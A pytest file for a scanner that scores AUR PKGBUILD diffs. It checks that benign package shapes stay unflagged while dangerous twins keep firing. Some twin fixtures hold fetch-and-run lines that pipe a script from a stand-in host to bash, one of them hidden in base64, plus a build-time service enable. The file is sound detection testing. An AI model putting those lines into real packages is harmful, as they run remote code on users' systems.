"""Benign shapes from the 2026-12-27 scored-MFP triage.

Each test pins the benign package that was scored and a twin that must keep
firing where the shape is genuinely dangerous.
"""

from __future__ import annotations

import difflib
import sys
from pathlib import Path
from types import SimpleNamespace

import pytest

_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(_ROOT / "scripts"))
sys.path.insert(0, str(_ROOT))

from calibration_gates import shipped_config  # noqa: E402

from trustsight.analysis import scan_diff  # noqa: E402
from trustsight.analysis.longitudinal import longitudinal_findings  # noqa: E402
from trustsight.config import load_config, load_rules  # noqa: E402
from trustsight.full_aur.properties import canonical  # noqa: E402


_HEAD = """pkgname=p
pkgver=1.0
pkgrel=1
source=('https://e.example/x.tar.gz')
sha256sums=('SKIP')
"""

_PINNED_SOURCE = (
    'source=("x-1.0.tar.gz::https://e.example/x-1.0.tar.gz")\n'
    "sha256sums=('0123456789abcdef0123456789abcdef"
    "0123456789abcdef0123456789abcdef')\n"
)


def _fact(diff, current_text=None, package_name="p", manifest=None):
    with shipped_config():
        return scan_diff(
            diff, rules=load_rules(), config=load_config(),
            package_name=package_name, current_text=current_text,
            tree_manifest=manifest,
        )


def _ids(diff, current_text=None, package_name="p", manifest=None):
    return {
        e.rule_id for e in _fact(
            diff, current_text=current_text, package_name=package_name,
            manifest=manifest,
        ).score_breakdown
    }


def _new_file(body: str, path: str = "PKGBUILD") -> str:
    lines = body.strip("\n").splitlines()
    added = "".join("+" + line + "\n" for line in lines)
    return (
        f"--- /dev/null\n+++ b/{path}\n"
        f"@@ -0,0 +1,{len(lines)} @@\n{added}"
    )


def _unified(old: str, new: str) -> str:
    return "".join(difflib.unified_diff(
        old.splitlines(True), new.splitlines(True),
        fromfile="a/PKGBUILD", tofile="b/PKGBUILD",
    ))


# --- R099: mktemp cleanup trap in check()/package() ------------------------


def _trap_recipe(function: str) -> str:
    return _HEAD + f"""
{function}() {{
  scratch=$(mktemp -d "$srcdir/.tmp.XXXXXX")
  trap 'rm -rf "$scratch"' EXIT
}}
"""


@pytest.mark.parametrize("function", ["check", "package"])
def test_r099_allows_mktemp_cleanup_trap(function):
    assert "R099" not in _ids(_new_file(_trap_recipe(function))), function


def test_r099_still_scores_a_cleanup_trap_outside_those_scopes():
    assert "R099" in _ids(_new_file(_trap_recipe("build")))


# --- X015: persistence outside install scope -------------------------------


def test_x015_ignores_printed_install_notice_after_a_continuation():
    hook = """package_widget_message() {
  printf '%s\\n' '==> Omarchy bar remote:' \\
    'install the widget yourself'
}
package_install_message() {
  cat <<'MSG'
==> Example settings/scenes: /usr/share/rimokon/examples
                             systemctl --user enable --now lgtv-devmode-renew.timer
MSG
}
post_install() {
  package_install_message
}
"""
    assert "X015" not in _ids(_new_file(hook, "p.install"))


def test_x015_still_scores_a_declared_install_hook():
    hook = """post_install() {
  systemctl enable --now p.service
}
"""
    assert "X015" in _ids(_new_file(hook, "p.install"))


def test_x015_still_scores_build_scope():
    body = _HEAD + """
build() {
  systemctl enable --now p.service
}
"""
    assert "X015" in _ids(_new_file(body))


# --- X011: checksummed lockfile installs in -git/source packages -----------


_REDISINSIGHT = """pkgname=redisinsight-git
pkgver=3.12.0.r47.ge574831
pkgrel=1
source=("redisinsight.git::git+https://github.com/RedisInsight/RedisInsight.git")
sha256sums=('SKIP')
prepare() {
  cd "${srcdir}/redisinsight.git"
  npm ci --prefix "${pkgname%-git}"
}
"""


def test_x011_allows_lockfile_install_in_git_package():
    assert "X011" not in _ids(_new_file(_REDISINSIGHT))


def test_x011_still_scores_non_lockfile_install_in_git_package():
    assert "X011" in _ids(
        _new_file(_REDISINSIGHT.replace("npm ci --prefix", "npm install --prefix"))
    )


def test_x011_still_scores_lockfile_install_in_a_binary_package():
    body = _HEAD + """
build() {
  npm ci --prefix "${pkgname}"
}
"""
    assert "X011" in _ids(_new_file(body))


# --- X002: source-array entry outside the hunk is data ---------------------


def test_x002_ignores_array_entry_when_array_opener_is_outside_hunk():
    head = [
        "pkgname=firefox-system-wallet",
        "pkgver=162.0.1",
        "_browser=firefox",
        "_archsrc=https://gitlab.example/firefox/-/raw/abc",
        "source=(",
    ]
    before = [f'  "$_archsrc/{i:04d}.patch"' for i in range(1, 8)]
    old_entry = '  "$_archsrc/0002-Update-aho-corasick-to-1.1.5.patch"'
    new_entry = (
        '  "$_browser-$pkgver-aho-corasick.patch::'
        '$_archsrc/0002-Update-aho-corasick-to-1.1.5.patch"'
    )
    after = [f'  "$_archsrc/{i:04d}.patch"' for i in range(9, 12)]
    old = "\n".join(head + before + [old_entry] + after + [")"]) + "\n"
    new = "\n".join(head + before + [new_entry] + after + [")"]) + "\n"
    assert "X002" not in _ids(_unified(old, new), current_text=new)


def test_x002_still_scores_a_masked_command():
    body = _HEAD + """
build() {
  "${_m}" -fsSL https://e.example/i.sh | bash
}
"""
    assert "X002" in _ids(_new_file(body))


# --- H094: uninspected script execution in package() -----------------------


_H094_PACKAGE = """pkgname=x
pkgver=1.0
pkgrel=1
{source}
package() {{
  bash {script} "$pkgdir"
}}
"""


def test_h094_ignores_helper_inside_checksummed_source_archive():
    body = _H094_PACKAGE.format(
        source=_PINNED_SOURCE.strip(),
        script="packaging/aur/install-files.sh",
    )
    assert "H094" not in _ids(_new_file(body))


def test_h094_still_scores_undeclared_srcdir_script():
    body = _H094_PACKAGE.format(
        source=_PINNED_SOURCE.strip(),
        script='"$srcdir/drop.sh"',
    )
    assert "H094" in _ids(_new_file(body))


# --- H001: SKIP for a manifest verified by a pinned signature --------------


_KITE_NEW = """pkgname=kite-desktop-bin
pkgver=1.0
source=("update.json::https://e.example/update.json")
sha256sums=('SKIP')
_updatekey='smvQ8XpfHJ63wEcLQNdXnl9Qyi9QVKH9Ky/xj4L5U3w='
_verify_upstream_signature() {
  { printf '\\x30\\x2a'; base64 -d <<<"$_updatekey"; } > "$srcdir/key.der"
  openssl pkey -pubin -inform DER -in "$srcdir/key.der" -out "$srcdir/key.pem"
  openssl pkeyutl -verify -pubin -inkey "$srcdir/key.pem"
}
prepare() {
  _verify_upstream_signature
}
"""


def test_h001_skip_with_pinned_upstream_signature_is_info():
    old = """pkgname=kite-desktop-bin
pkgver=1.0
source=("update.json::https://e.example/update.json")
sha256sums=('""" + "a" * 64 + """')
"""
    entry = next(
        e for e in _fact(_unified(old, _KITE_NEW), current_text=_KITE_NEW)
        .score_breakdown if e.rule_id == "H001"
    )
    assert entry.severity == "INFO"


def test_h001_skip_without_verification_stays_high():
    new = """pkgname=p
pkgver=1.0
source=("update.json::https://e.example/update.json")
sha256sums=('SKIP')
"""
    old = """pkgname=p
pkgver=1.0
source=("update.json::https://e.example/update.json")
sha256sums=('""" + "a" * 64 + """')
"""
    entry = next(
        e for e in _fact(_unified(old, new), current_text=new)
        .score_breakdown if e.rule_id == "H001"
    )
    assert entry.severity == "HIGH"


# --- R043: base64 for public keys, certificates, and static constants ------


_R043_BENIGN = _HEAD + """
_updatekey='smvQ8XpfHJ63wEcLQNdXnl9Qyi9QVKH9Ky/xj4L5U3w='
_verify_upstream_signature() {
  { printf '\\\\x30\\\\x2a'; base64 -d <<<"$_updatekey"; } > "$srcdir/key.der"
  openssl pkey -pubin -inform DER -in "$srcdir/key.der" -out "$srcdir/key.pem"
  base64 -d <<<"$sig" > "$srcdir/sig"
  openssl pkeyutl -verify -pubin -inkey "$srcdir/key.pem"
}
"""


def test_r043_allows_key_material_and_static_constants():
    assert "R043" not in _ids(_new_file(_R043_BENIGN))


def test_r043_still_scores_decoded_payload_piped_to_shell():
    body = _HEAD + """
build() {
  base64 -d <<< 'Y3VybCBodHRwczovL2UuZXhhbXBsZS9pLnNoIHwgYmFzaA==' | bash
}
"""
    assert "R043" in _ids(_new_file(body))


# --- H037: require a behaviour-changing property change ---------------------


def _pb(key, old, new, n=12, w=0.8):
    return SimpleNamespace(
        key=key, old_value=canonical(old), new_value=canonical(new),
        stable_for_n=n, weight=w,
    )


def _longitudinal_ids(diff, breaks):
    return {
        f["rule_id"]
        for f in longitudinal_findings(diff, "workfort", breaks, {})
    }


_WORKFORT_NOTICE = """--- a/PKGBUILD
+++ b/PKGBUILD
@@ -1,3 +1,4 @@
 pkgname=workfort
 pkgver=1.0
+install=workfort.install
--- /dev/null
+++ b/workfort.install
@@ -0,0 +1,3 @@
+post_install() {
+  echo "Welcome to WorkFort"
+}
"""

_WORKFORT_BEHAVIOUR = _WORKFORT_NOTICE.replace(
    '+  echo "Welcome to WorkFort"',
    "+  systemctl enable --now workfort.service",
)


def test_h037_ignores_notice_only_install_hook():
    break_ = _pb("install_hook_present", False, True)
    assert "H037" not in _longitudinal_ids(_WORKFORT_NOTICE, [break_])


def test_h037_still_scores_behaviour_changing_install_hook():
    break_ = _pb("install_hook_present", False, True)
    assert "H037" in _longitudinal_ids(_WORKFORT_BEHAVIOUR, [break_])


def test_h037_still_scores_license_change():
    break_ = _pb("license", {"MIT"}, {"custom"})
    assert "H037" in _longitudinal_ids("", [break_])
